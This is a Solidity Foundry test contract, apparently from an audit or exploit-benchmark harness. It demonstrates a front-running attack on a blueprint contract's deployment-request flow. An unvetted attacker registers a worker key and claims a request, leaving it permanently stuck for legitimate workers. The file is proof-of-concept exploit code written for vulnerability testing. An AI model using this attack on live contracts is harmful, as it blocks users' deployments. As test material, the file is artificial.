// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9120_L03_r3 is ExhibitHarness {
    address user = makeAddr("user");
    address legitWorker = makeAddr("legitWorker");
    address freshWorker = makeAddr("freshWorker");
    address attacker;

    function _setup() internal {
        attacker = makeAddr("attacker");
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 10e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 5e18);
        mockToken.mint(user, 1_000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);
    }

    function _createAgent(bytes32 pid) internal returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(pid, "proposal", address(0), "https://server", address(mockToken));
    }

    function _tryPick(address w, bytes32 pid, bytes32 rid) internal returns (bool ok) {
        vm.prank(w);
        (ok,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid, rid)
        );
    }

    function exploit() internal override {
        _setup();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 rid1 = _createAgent(pid1);
        bytes32 rid2 = _createAgent(pid2);

        // probe 1: a legitimate worker picks up the open request 1 (normal flow succeeds)
        vm.prank(legitWorker);
        _probe("workerPickup", address(blueprint), abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid1, rid1));
        assertTrue(_tryPick(legitWorker, pid1, rid1), "probe1: legit pickup failed");

        // attack: unvetted attacker registers as worker and front-runs/hijacks request 2
        vm.prank(attacker);
        blueprint.setWorkerPublicKey("pk");
        vm.prank(attacker);
        assertTrue(blueprint.submitDeploymentRequest(pid2, rid2), "attacker pickup failed");

        // probe 2: a fresh legitimate worker can no longer pick up request 2 (stuck forever,
        // no proof can ever be submitted since only the attacker is the recorded worker)
        vm.prank(freshWorker);
        _probe("workerPickup", address(blueprint), abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, rid2));
        assertFalse(_tryPick(freshWorker, pid2, rid2), "hijacked request still pickable");

        // attacker never submits proof: request permanently stuck, no deployment proof exists
        assertFalse(_tryPick(attacker, pid2, rid2), "re-pick should be blocked");
    }
}
